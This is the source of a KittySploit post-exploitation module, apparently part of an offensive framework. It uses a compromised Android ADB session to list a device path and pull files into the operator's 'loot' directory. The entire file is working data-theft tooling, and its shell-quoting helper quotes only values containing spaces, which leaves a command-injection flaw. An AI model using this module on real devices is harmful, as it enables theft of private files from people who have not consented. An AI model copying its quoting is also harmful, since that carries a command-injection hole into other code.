#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Pull a remote file from the device into local loot via ppadb."""

import os
import time

from kittysploit import *
from lib.post.adb.session import AdbSessionMixin


class Module(Post, AdbSessionMixin):
    __info__ = {
        "name": "ADB Pull Loot File",
        "description": "Pull a device file path to operator loot (requires ppadb pull on session)",
        "author": "KittySploit Team",
        "session_type": SessionType.ANDROID,
        "tags": ["android", "adb", "loot", "manage", "post"],
        "agent": {"risk": "intrusive", "approval_required": True, "produces": ["loot"]},
    }

    remote_path = OptString("/sdcard/Download/", "Remote file path on device", True)
    local_path = OptString("", "Local path (empty = output/adb/pull/...)", False)

    def run(self):
        remote = str(self.remote_path or "").strip()
        if not remote:
            print_error("remote_path required")
            return False

        device, serial, _data = self.adb_device_info()
        if device is None:
            print_error("No ppadb device on session — cannot pull")
            return False

        local = str(self.local_path or "").strip()
        if not local:
            base = os.path.join(
                os.getcwd(),
                "output",
                "adb",
                "pull",
                serial or "device",
                str(int(time.time())),
            )
            os.makedirs(base, exist_ok=True)
            local = os.path.join(base, os.path.basename(remote.rstrip("/")) or "loot.bin")
        else:
            local = os.path.abspath(local)
            os.makedirs(os.path.dirname(local), exist_ok=True)

        test = self.adb_run(f"ls -la {_shlex(remote)} 2>/dev/null").strip()
        if test:
            print_info(f"Remote: {test[:400]}")

        if not self.adb_pull(remote, local):
            print_error("adb pull failed (path missing or pull unsupported)")
            return False

        if os.path.isfile(local):
            print_success(f"Pulled {remote} -> {local} ({os.path.getsize(local)} bytes)")
            return True
        print_warning("Pull reported success but local file missing")
        return False


def _shlex(value: str) -> str:
    if " " in value:
        return "'" + value.replace("'", "'\\''") + "'"
    return value